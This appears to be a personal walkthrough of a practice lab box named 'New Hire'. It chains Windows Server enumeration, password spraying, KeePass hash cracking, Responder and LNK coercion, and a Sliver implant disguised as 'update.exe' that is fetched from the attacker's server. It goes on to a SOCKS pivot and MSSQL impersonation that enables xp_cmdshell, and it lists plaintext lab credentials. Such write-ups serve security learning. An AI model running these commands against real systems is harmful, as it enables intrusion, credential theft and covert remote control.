# New Hire

Created by: Wallhid3r
Project: Hacksmarter

## Enumeration

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ nmap -sC -sV -T4 10.0.25.128 -oN nmapscanTCP.txt   
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-15 20:24 +0100
Stats: 0:00:25 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 98.03% done; ETC: 20:24 (0:00:00 remaining)
Nmap scan report for 10.0.25.128
Host is up (0.12s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-15T19:24:47+00:00; -24s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-15T19:24:27+00:00
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-15T19:24:31
|_  start_date: N/A
|_clock-skew: mean: -24s, deviation: 0s, median: -24s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 42.77 seconds

```

## Rustscan

```bash
──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ rustscan -a 10.0.25.128 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: Where scanning meets swagging. 😎

[~] The config file is expected to be at "/home/kli/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open 10.0.25.128:135
Open 10.0.25.128:139
Open 10.0.25.128:445
Open 10.0.25.128:3389
Open 10.0.25.128:5985
Open 10.0.25.128:49670
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A" on ip 10.0.25.128
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-15 20:27 +0100
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 20:27
Completed NSE at 20:27, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 20:27
Completed NSE at 20:27, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 20:27
Completed NSE at 20:27, 0.00s elapsed
Initiating Ping Scan at 20:27
Scanning 10.0.25.128 [4 ports]
Completed Ping Scan at 20:27, 0.13s elapsed (1 total hosts)
mass_dns: Using DNS server 192.168.136.2
Initiating Parallel DNS resolution of 1 host. at 20:27
mass_dns: 0.00s 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 20:27, 0.50s elapsed
Initiating SYN Stealth Scan at 20:27
Scanning 10.0.25.128 [6 ports]
Discovered open port 135/tcp on 10.0.25.128
Discovered open port 139/tcp on 10.0.25.128
Discovered open port 445/tcp on 10.0.25.128
Discovered open port 5985/tcp on 10.0.25.128
Discovered open port 3389/tcp on 10.0.25.128
Discovered open port 49670/tcp on 10.0.25.128
Completed SYN Stealth Scan at 20:27, 0.13s elapsed (6 total ports)
Initiating Service scan at 20:27
Scanning 6 services on 10.0.25.128
Completed Service scan at 20:28, 55.63s elapsed (6 services on 1 host)
Initiating OS detection (try #1) against 10.0.25.128
Retrying OS detection (try #2) against 10.0.25.128
Initiating Traceroute at 20:28
Completed Traceroute at 20:28, 3.02s elapsed
Initiating Parallel DNS resolution of 2 hosts. at 20:28
mass_dns: 0.00s 2/2 [#: 1, OK: 0, NX: 2, DR: 0, SF: 0, TR: 2, SY: 0]
Completed Parallel DNS resolution of 2 hosts. at 20:28, 0.50s elapsed
NSE: Script scanning 10.0.25.128.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 20:28
Completed NSE at 20:29, 20.40s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 20:29
Completed NSE at 20:29, 0.58s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 20:29
Completed NSE at 20:29, 0.00s elapsed
Nmap scan report for 10.0.25.128
Host is up, received echo-reply ttl 126 (0.12s latency).
Scanned at 2026-12-15 20:27:55 CET for 85s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Issuer: commonName=WIN-0MTGMLVOBBO
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-29T19:25:58
| Not valid after:  2027-02-28T19:25:58
| MD5:     c39e d38e 37eb 4466 089b 4795 fc90 dabc
| SHA-1:   f207 146c 2797 cc64 6189 fc58 07ff 3823 bea7 06db
| SHA-256: ed2f d5f1 fb1b 1193 7e3c 008f b5b4 2c2f f69d 2f7c 0e52 31d3 c135 7415 d799 3806
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQM2WaS7IG0JRNzqygLJly1zANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wHhcNMjYwODI5MTkyNTU4WhcNMjcw
| MjI4MTkyNTU4WjAaMRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDHvX2Pg0upmN5uiRYQyHfuTPPWPxt6yK2d
| f2Z+ClYMm/vZ+rgKrLOcfFl5L6hRZmhULfo/haWGZZ9mFdQCdLfEOW9S6lQ+hODu
| VOkDVXYclVF8SJQzQybrRocWDb8CTI1oJOMSo5870XItvaAKSCHtbFnOWBI9nivr
| wSDrcFFu/DR97QbUPBdjQp84CWmV7cmCX5dTubvFxRN2fur4gE0zH37qEgOlYtTU
| czLhtFesvsRa5mJsVeXT8yUf/uA98iKNH1geFo9GxBXUVxuHH9br/aJmkk0K1dcP
| M9EVU3SUQoF7p/TnbBV/DyFERycjK9vOKbWLV2C2w/DNunYsqYGtAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAQAlzR737ucY37+9owMbk/CBCyre6OcW/3vKL8O8vQccr2I5ONZqr9grJ
| tDU45PxkztLJ4Qpc/T8Kxu6isono5gPVIJo8g1rGmwQ+RBTeVEejoPcBMxoff9Yl
| B3zOOVRXp9Tz4aiBAVNor6Rv07KAzb51TbYu+XZxlue/meBv2ZBP3q/HbQYMu9Ou
| gC26QHQrOfy/u2NenqQr2EtPLASqVlKmiIQTUvSKpXzn6GampLCFO+mmDRWITj6m
| YDa3c90zDNw5lLhClnyFf4eRcXNfjxI/hkyZ0Kl8xwxtix9RGXU+1dGLFYVxmv29
| T/5fe5K1nkZ+XQynyDEsUe2X+UH33g==
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-15T19:28:36+00:00
|_ssl-date: 2026-12-15T19:28:56+00:00; -24s from scanner time.
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.991%E=4%D=12/15%OT=135%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B219510%P=x86_64-pc-linux-gnu)
SEQ(SP=100%GCD=1%ISR=10C%TI=I%TS=A)
SEQ(SP=105%GCD=1%ISR=10A%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.006 days (since Tue Dec 15 20:21:04 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -24s, deviation: 0s, median: -24s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 48414/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 28517/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 31971/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 36505/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time: 
|   date: 2026-12-15T19:28:39
|_  start_date: N/A

TRACEROUTE (using port 135/tcp)
HOP RTT       ADDRESS
1   126.50 ms 10.200.0.1
2   ...
3   127.80 ms 10.0.25.128

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 20:29
Completed NSE at 20:29, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 20:29
Completed NSE at 20:29, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 20:29
Completed NSE at 20:29, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 85.70 seconds
           Raw packets sent: 105 (9.330KB) | Rcvd: 36 (2.462KB)

```

Dumping users

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ nxc smb  10.0.25.128 -u 'Guest' -p '' --rid-brute
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\Guest: 
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  500: WIN-0MTGMLVOBBO\Administrator (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  501: WIN-0MTGMLVOBBO\Guest (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  503: WIN-0MTGMLVOBBO\DefaultAccount (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  504: WIN-0MTGMLVOBBO\WDAGUtilityAccount (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  513: WIN-0MTGMLVOBBO\None (SidTypeGroup)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  1000: WIN-0MTGMLVOBBO\tim.torner (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  1001: WIN-0MTGMLVOBBO\jose.castillo (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  1002: WIN-0MTGMLVOBBO\fred.green (SidTypeUser)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  1003: WIN-0MTGMLVOBBO\SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)                                                                                                    
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  1005: WIN-0MTGMLVOBBO\sysadmin (SidTypeUser)
                                                                                                   
```

Temporary password

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire/smb]
└─$ cat employees.eml        
From: Fred Green <fred.green@megacorp.com>
To: Lynda Smith <lynda.smith@megacorp.com>
Subject: Employees
Date: Thu, 21 May 2026 10:15:00 -0600
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 7bit

Accounts for new employees have been set up, temporary password is MegaCorp2026!

They will have to change the password once they login.
```

## Compromised hosts `tim.torner` & `jose.castilo`

```bash
──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ nxc smb 10.0.25.128 -u hosts.txt -p 'MegaCorp2026!' --shares --continue-on-success

SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026! 
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026! 
```

## Getting keepass db hash

```bash
(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ keepass2john Database.kdb 
Database.kdb:$keepass$*1*600000*0*0b9870a69b6e6425d3168155477ba307*c80096d4bd375da8698c0440bf84ec510fa779aab3b765e7f05cea5a8aaeb4bf*4dbf3321dfd9dba6b57c893c3962f72d*b41fe8996743ffc662b47e9424bfe870e6118f7fd361567a085a5585e91a69fa*1*1872*42a5f56dc9e29b92381f42a5d659f0314cac24ba7b5d71fa63c1bd814510809ef89af14850c9faca774aecdbb92a57c87aa9e20f75bf1c4ed893ecd5a5285b627d32348af3b17399b0bd1c45f2a8ebd4ddff639e67d250e020021d23572e5359631d489941d7d325db63780cd0d403441ba41ee2729f928e375434686aba2c98eab62fc0e34e734831267cb072917eeb6f529e324729cfb75ae9da571b4dfe9130ec7fbefa158168cef8e5ac1ea814d857f7abb5656339e0b65e45c2de7043905547821c045bbbc6f99edba733ddb0390a0f5030dc4f56bc6e85d04d6b25919d0bdcd7785451f4ced3a22b477f1ac1201979af73dd669501761bfb3f03fde263d439d9ed84201d37b21c4410a38dde6f5ebf81e15b099b400ce4b9d4b89d225553b84249a1b1a98313ee7571bf2c08d9069f6b82fcd009f21ea9bd053bc4981a6ece76c32561ff33e6848276792822f838994893a723b73f8d9a6d3577ee8704d816b0d4165a307e626de8fc57950395684cdb7e008f85565bf06bd144daa44bc3103d09477ed3cd0e3a9688f16181b75d9a334cb34a10d7ba48a672490d29d74229061d7324e5cece398320c9ef0c0ae181b9d400e8263caa4a74f04038a8c26a318ec208f93ca7d91696aa3b0a056c9798d826f5ae1e35e38c2cab18e6590af8c4c8924f80b65b46cbb80726cea02f4ede34382d37f4e112e7e21fe62aebc7f92122e7cf6969b18c8d459d8ed51fd8afbaa0f1beb95b9d77a4708a9567bd267d3720e184bd4b7b6300d3a426ee64386e32d855c8d64e955c1011f661dc98bf0fa64bd8a7576b4dda999273467b1731b2622a6c4d3492d40fdb53c81fafdaad9700b6d8b4e750a2848cda522ce313dd3a400de490f7ae0b917884900eddd3a7265c64bbd38eaaf3006df3af904de49afbc2b46c29d672c1512b12b5e5dec311411920465cdf95b2386071d1a09990b43a8394bd0ba9cc487e35527bf8fcd7d71a3e482b65fa630131038f3c0cbe22f3177eb4cda96987371d385a56fc4cbedfeb00755dc1a2cada7e9d3ff7c03ba32ae5acf95077f9b796e7f56712f37ab6554ae5d5e76c4e1c80234036f2163ed2cca8b390d9d44d5591e5ee7cfcb753dc1a1f80be78f9614a9d8e37a62e28e15c5e66a81468e62c0c4802ad4184fe55008b152d7abd55ac46cc3dceaedd89295f6a83d3cd6a36dc6bbd38dc7e8e71fc03548d4de844169c693a92076b670f7f63cf02524d66ee32684f83e09a97932e03514a746038afbe79d83c0f2014828c48c57d605e458041068f59dcf8c4b6666f5d89f824f87ee6afecac60e3d3e368a1d564d27418dc337d0b515a389951bd5b64c2639d47760dbc602c79e70e4e4a14ae2b0b749185559e5274fd61ca1107320be01f3b477eecd719776c2067201a9b776a1862fcf14a7f7e6ac372e9950eb4fd6922380e8985c85765e82c1d8645ba5b3709d61ebea6493b0b9d9fcc8275f3855cf6b99aa649e56f1065f7896a6012e918918793a32241c66d772cb202adcc43acf9e3d805536de192a8c654a2e8437455d371d6081f093a10187114d7d672023f73075d9c317984badbeecc1f69fbaaa75d50654da5c83613167650d9b788ac1e799e118afd023c600d1a80e52a81aa5dfc8778fb939e0fd5bab035b054518727b4052eb669a9de748d01d8c91becd4299a0d36e96b86e869cebf2da4ffd1f330389f132e44e08ada5393976993d41b670b3190af1614008f9999df8835eec75c15a394f743dc761267b308de45569d04e680d4f4f26b83716644bb92a151ab5880ed9beafe062a81abc1cae4ceddd04941b4dfdfdaff90da485b390fd911f8e49385333df149778e76c16315d81569298ae7b2c76459b3b2f0742e771a5361cd77efeba6aa7e064db4c6e42a911e9e9d67623a3e84b01e4d7747c8b5d2f5bf014cb8393213a9f6cf82128f7daf74190e3dbc4d94c217d2ffd5ed023cc465574b4c71f729d818cd704fe4763695c8a65fb30da3cd4cf6e33bb619cec919e08bb6a24ffa43eb0fdd3c35ebca08be8fcb697d82e12eaea7f1cf311f96d32cf35d2f8e1bccb49108fe62a492a8ebe05b172a66e1002a917e03a386f24857bb0581612e1f7ea74529cd2c9bf51693e0237701012daf3e87f23d393d8e2cd2f2d11e3ee38881042b9858960581ffac60c16c1d9b5023160feec3359dc0c90dc08ca3ca4777fee590c3e0201a8f733f8ed2508808670d199d2e84ad6780feb86df0aec82eedb1f10a7f09108dab4626a98266689b3db42b097dea99f45ac2cdc54e30d9305a7b93f995184c05fcbf18938a05febd3c8a9d332bb0d7d92a4234ee82987fdc8286e3a5857f6f06411caf611b34e769f794c0f790dd5dc9dda4e3b27568603540777d351272a3e06c4f17259c46939dd9d4a13c098719fd36777897699e8814a49a988f5fdb5468f8f9b89e97e079903e40ed13777466fb22af905cff363652ac1ccefdb41745b4f2ce64edd086c05383ed0159d057a964fbac507bf4f630924686cc3132fbd9b494feeef8b039c662f1567dcefdd54fb9cf2e3bb3ba02faee589b867ec6efd21379d63a96c2c9538964e8b3d3d1acb7115df38b27edd9aea276a8b3d24bc27d59ba47c8da8deb

```

Cracked by john 

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [AES/Argon2 256/256 AVX2])
Cost 1 (t (rounds)) is 600000 for all loaded hashes
Cost 2 (m) is 0 for all loaded hashes
Cost 3 (p) is 0 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
Will run 4 OpenMP threads
Note: Passwords longer than 41 [worst case UTF-8] to 124 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
princess         (?)     
1g 0:00:00:00 DONE (2026-12-15 21:12) 25.00g/s 200.0p/s 200.0c/s 200.0C/s iloveyou..rockyou
Use the "--show" option to display all of the cracked passwords reliably
Session completed

```

Installed

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ chmod +x KeePassXC-2.8.0-1-x86_64.AppImage 
                                                
```

![image.png](image.png)

fred.green : 7ERRI9Q0YEfvJYF

testaccount : noodlebooger90000

legacyadmin : hrCrazh5zKagLPQiD6wM

## running responder

```bash
──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ sudo responder -I tun0               
[sudo] hasło użytkownika kli: 
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[+] You don't have an IPv6 address assigned on tun0.

[*] Tips jar:
    USDT -> 0xCc98c1D3b8cd9b717b5257827102940e4E17A19A
    BTC  -> bc1q9360jedhhmps5vpl3u05vyg4jryrl52dmazz49

```

```bash
──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ nxc smb  10.0.25.128 -u 'fred.green' -p '7ERRI9Q0YEfvJYF' -M slinky -o SERVER=10.200.143.77 NAME=hsm SHARES=IT
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF 
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  Share           Permissions     Type       Remark
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  -----           -----------     ----       ------
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  C$                              DISKTREE   Default share
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  HR              READ            DISKTREE   
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  IPC$            READ            IPC        Remote IPC
SMB         10.0.25.128     445    WIN-0MTGMLVOBBO  IT              READ,WRITE      DISKTREE   
SLINKY      10.0.25.128     445    WIN-0MTGMLVOBBO  [+] Found writable share: IT
SLINKY      10.0.25.128     445    WIN-0MTGMLVOBBO  [+] Created LNK file on the IT share
                                                                                               
```

## Setting and upload mimikatz and update by sliver

```bash
                                                                                                                    
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ sudo python -m http.server 8000   
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.0.25.128 - - [16/Dec/2026 17:15:15] "GET /update.exe HTTP/1.1" 200 -

```

```bash
[127.0.0.1] sliver > generate --mtls 10.200.143.77:444 --os windows --arch amd64 --format exe --save '/home/kli/hsm/new hire/update.exe'

[*] Generating new windows/amd64 implant binary
[*] Symbol obfuscation is enabled
[*] Build completed in 1m21s
[*] Implant saved to /home/kli/hsm/new hire/update.exe

[127.0.0.1] sliver > sessions

[*] No sessions 🙁

[127.0.0.1] sliver > mtls -L 0.0.0.0 -l 444

[*] Starting mTLS listener ...

[*] Successfully started job #1

[127.0.0.1] sliver > sessions

[*] No sessions 🙁

[*] Session 71bcfff6 LONG-TERM_PLATYPUS - 10.0.25.128:49934 (WIN-0MTGMLVOBBO) - windows/amd64 - Wed, 16 Dec 2026 17:16:49 CET

[127.0.0.1] sliver > sessions

 ID         Transport   Remote Address      Hostname          Username     Operating System   Health  
========== =========== =================== ================= ============ ================== =========
 71bcfff6   mtls        10.0.25.128:49934   WIN-0MTGMLVOBBO   fred.green   windows/amd64      [ALIVE] 

[127.0.0.1] sliver > sessions -i 71bcfff6 

[*] Active session LONG-TERM_PLATYPUS (71bcfff6)

```

```bash
Evil-WinRM* PS C:\Users\fred.green\Desktop> wget http://10.200.143.77:8000/update.exe -o update.exe
*Evil-WinRM* PS C:\Users\fred.green\Desktop> dir -force

    Directory: C:\Users\fred.green\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/16/2026   8:09 AM        1355264 mimikatz.exe
-a----        12/16/2026   8:15 AM       15781376 update.exe
-a----         5/22/2026  10:20 AM             11 user.txt

*Evil-WinRM* PS C:\Users\fred.green\Desktop> "C:/Users/fred.green/Desktop/update.exe"
C:/Users/fred.green/Desktop/update.exe
*Evil-WinRM* PS C:\Users\fred.green\Desktop> ./update.exe

```

```bash

[127.0.0.1] sliver (LONG-TERM_PLATYPUS) > whoami

Logon ID: WIN-0MTGMLVOBBO\fred.green
[*] Current Token ID: WIN-0MTGMLVOBBO\fred.green
[127.0.0.1] sliver (LONG-TERM_PLATYPUS) > 

```

```bash
[127.0.0.1] sliver (LONG-TERM_PLATYPUS) > execute -s cmd.exe /c tasklist

[*] Execute: cmd.exe [/c tasklist]
[*] Output saved to /tmp/execute_WIN-0MTGMLVOBBO_202612161621504190096824.log
[*] Output:
[*] Stderr:
ERROR: Access denied
[!] Exited with status 1!

[127.0.0.1] sliver (LONG-TERM_PLATYPUS) > shell

[*] Shell management: `shell ls`, `shell attach <id>`
[*] Escape: press Ctrl-] to return to the Sliver client
[*] Opening shell tunnel ...

[*] Started remote shell [1] with pid 2576

PS C:\Users\fred.green\Desktop> wmic process list 
wmic process list
ERROR:
Description = Access denied
PS C:\Users\fred.green\Desktop> Get-Process
Get-Process

```

## SQL service

```bash
                                                                                                                    
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ nmap -p 1433 10.0.143.77 -Pn -v                                                                               
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 17:24 +0100
Initiating Parallel DNS resolution of 1 host. at 17:24
Completed Parallel DNS resolution of 1 host. at 17:24, 0.50s elapsed
Initiating SYN Stealth Scan at 17:24
Scanning 10.0.143.77 [1 port]
Completed SYN Stealth Scan at 17:24, 2.04s elapsed (1 total ports)
Nmap scan report for 10.0.143.77
Host is up.

PORT     STATE    SERVICE
1433/tcp filtered ms-sql-s

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 2.58 seconds
           Raw packets sent: 2 (88B) | Rcvd: 0 (0B)

```

internally

## socks5 proxy with sliver (`socks5 start`)

 sudo nano /etc/proxychains4.conf  change port to socks5 to shell from machine

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ sudo proxychains -q nmap -p 1433 10.0.25.128 -sT -v
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 17:45 +0100
Initiating Ping Scan at 17:45
Scanning 10.0.25.128 [4 ports]
Completed Ping Scan at 17:45, 0.14s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 17:45
Completed Parallel DNS resolution of 1 host. at 17:45, 0.50s elapsed
Initiating Connect Scan at 17:45
Scanning 10.0.25.128 [1 port]
Discovered open port 1433/tcp on 10.0.25.128
Completed Connect Scan at 17:45, 0.27s elapsed (1 total ports)
Nmap scan report for 10.0.25.128
Host is up (0.11s latency).

PORT     STATE SERVICE
1433/tcp open  ms-sql-s

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 1.03 seconds
           Raw packets sent: 4 (152B) | Rcvd: 1 (28B)
                                                           
```

## connecting to sqlclient

```bash
┌──(kli㉿wallhid3r)-[~/hsm/new hire]
└─$ sudo proxychains -q impacket-mssqlclient fred.green:'7ERRI9Q0YEfvJYF'@10.0.25.128 -windows-auth 
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server  (17.0.1000)
[!] Press help for extra shell commands
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> 

```

we can impersonate [fred.green](http://fred.green) to sa

```bash
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> enum_impersonate
execute as   database   permission_name   state_desc   grantee                      grantor   
----------   --------   ---------------   ----------   --------------------------   -------   
LOGIN                   IMPERSONATE       GRANT        WIN-0MTGMLVOBBO\fred.green   sa       
```

```bash
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> exec_as_login sa
SQL (sa  dbo@master)> enable_xp_cmdshell
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> 

